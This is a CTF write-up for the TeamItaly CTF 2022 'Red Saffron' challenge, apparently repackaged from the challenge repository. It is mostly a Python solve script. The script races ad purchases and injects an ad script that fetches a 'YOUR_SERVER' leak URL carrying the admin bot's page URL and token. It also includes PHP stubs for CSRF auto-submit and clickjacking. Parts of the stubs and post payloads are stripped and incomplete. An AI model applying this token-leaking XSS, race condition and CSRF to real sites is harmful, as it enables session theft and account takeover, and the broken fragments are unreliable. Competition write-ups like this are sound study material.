# TeamItaly CTF 2022

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-69E66B14180CAAD6`
> Repository: TeamItaly/TeamItalyCTF-2022
> Original path: RedSaffron/README.md
> Source: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/RedSaffron/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** TeamItalyCTF 2022
**Difficulty:** 

## Description

Red Saffron is a website where users can store public and private recipes. The target of the attack is the admin, emulated by a bot, and it's private recipe where the flag is stored. It's possible to register two type of users in the webapp, authors and advertisers. An author can create new recipes (public or private) and will get paid if an advertiser buys an ad on its recipe. An advertiser can publish ads on the existing recipes and pay the author.

## Concept

Red Saffron is a website where users can store public and private recipes. The target of the attack is the admin, emulated by a bot, and it's private recipe where the flag is stored. It's possible to register two type of users in the webapp, authors and advertisers. An author can create new recipes (public or private) and will get paid if an advertiser buys an ad on its recipe. An advertiser can publish ads on the existing recipes and pay the author.

## Objective

Reproduce the documented solution for TeamItaly CTF 2022 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import requests
import urllib.parse
import random
import string
import re
from threading import Thread

AUTH_HOST = 'http://uauth.challs.teamitaly.eu'
BLOG_HOST = 'http://saffron.challs.teamitaly.eu'
LEAK_URL = 'http://YOUR_SERVER/?leak='
ATTACK_URL = 'http://YOUR_SERVER/start.php'

def generate_random_string(n=10):
    return ''.join(random.choices(string.ascii_letters, k=n))

def generate_random_user(role):
    return {
        'username': generate_random_string(),
        'password': generate_random_string(),
        'role': role
    }

def register(user):
    r = requests.post(AUTH_HOST + '/register?redirect_uri=' + urllib.parse.quote(BLOG_HOST + '/registered'), data={
        'username': user['username'],
        'password': user['password'],
        'role': user['role']
    })
    assert(r.status_code == 200)

def login(user):
    r = requests.post(AUTH_HOST + '/auth?redirect_uri=' + urllib.parse.quote(BLOG_HOST + '/cb') + '&response_type=token', data={
        'username': user['username'],
        'password': user['password']
    })

    assert(r.status_code == 200)
    m = re.search(r'token=<REDACTED_SECRET>', r.url)
    assert(m)
    user['token'] = m[1]
    return m[1]

def new_post(user, content):
    r = requests.post(BLOG_HOST + '/new', data={
        'title': generate_random_string(),
        'content': content
    },
        cookies={
        'token': user['token']
    })

    assert(r.status_code == 200)
    return r.url.split('/')[-1]

def get_user_balance(user):
    r = requests.get(BLOG_HOST + '/me', cookies={
        'token': user['token']
    })
    m = re.search(
        r'Username: (.+)\s+\s+Role: (.+)\s+\s+Balance: (\d+)', r.text)
    assert(m)
    return int(m[3])

def ad_is_free(user, recipeid, content):
    r = requests.post(BLOG_HOST + '/buyad', data={
        'ad': content,
        'recipeid': recipeid
    },
        cookies={
        'token': user['token']
    })

    if('ad already taken' in r.text):
        return False
    return True

def buy_ad_race_condition(user, recipeid, content):
    r = requests.post(BLOG_HOST + '/buyad', data={
        'ad': content,
        'recipeid': recipeid
    },
        cookies={
        'token': user['token']
    })

    if ('you need to be an advertiser to buy an ad' in r.text
            or 'not enough money' in r.text):
        print('.', end='')
        return

    if('ad already taken' in r.text
       or 'UNIQUE constraint failed' in r.text):
        print('V', end='')
        return

    print('?', end='')

author = generate_random_user('author')
register(author)
login(author)

advertiser = generate_random_user('advertiser')
register(advertiser)
login(advertiser)

post_payload = f'''

'''
recipeid_clickjacking_1 = new_post(author, post_payload)
recipeid_get_money = new_post(author, 'ciao')

print(author)
print(advertiser)

while(True):
    print(
        f'\n\nSet the csrf server to buy the ad of post: {recipeid_get_money}')
    print(
        f'Make the bot visit the post with recipeid: {recipeid_clickjacking_1}')

    input('\nEnter to continue...')

    balance = get_user_balance(author)

    print(f'\nBalance: {balance}\n')

    if(balance >= 100):
        break

    print('Retry')

while (True):
    recipeid_attack = new_post(author, 'ciao')
    if (recipeid_attack[:2] == 'cb'):
        break

payload_ad = f"fetch('{LEAK_URL}' + encodeURIComponent(document.baseURI))"

threads = []
for _ in range(20):
    t = Thread(target=buy_ad_race_condition,
               args=(author, recipeid_attack, payload_ad))
    threads.append(t)
    t.start()

    t = Thread(target=buy_ad_race_condition, args=(
        advertiser, recipeid_attack, payload_ad))
    threads.append(t)
    t.start()

for t in threads:
    t.join()

post_payload = f'''

'''
recipeid_clickjacking_2 = new_post(author, post_payload)

print('\n\nExploit post id is: ' + recipeid_attack)
print('Make the bot visit the post ' +
      recipeid_clickjacking_2 + ' to leak the token')
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```php
// index.php

start exploit

Last leaked data:
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```php
// start.php

    window.open('')
    document.location = ''
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```php
// csrf.php

" method="POST">
    " />
    
    Buy

    setTimeout(() => {
        document.getElementById('submit').click()
    }, 4000);
```

## Source

- Repository: `TeamItaly/TeamItalyCTF-2022`
- Path: `RedSaffron/README.md`
- Commit: `56f6d1c2a951132080269782c451692150518d44`
- URL: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/RedSaffron/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
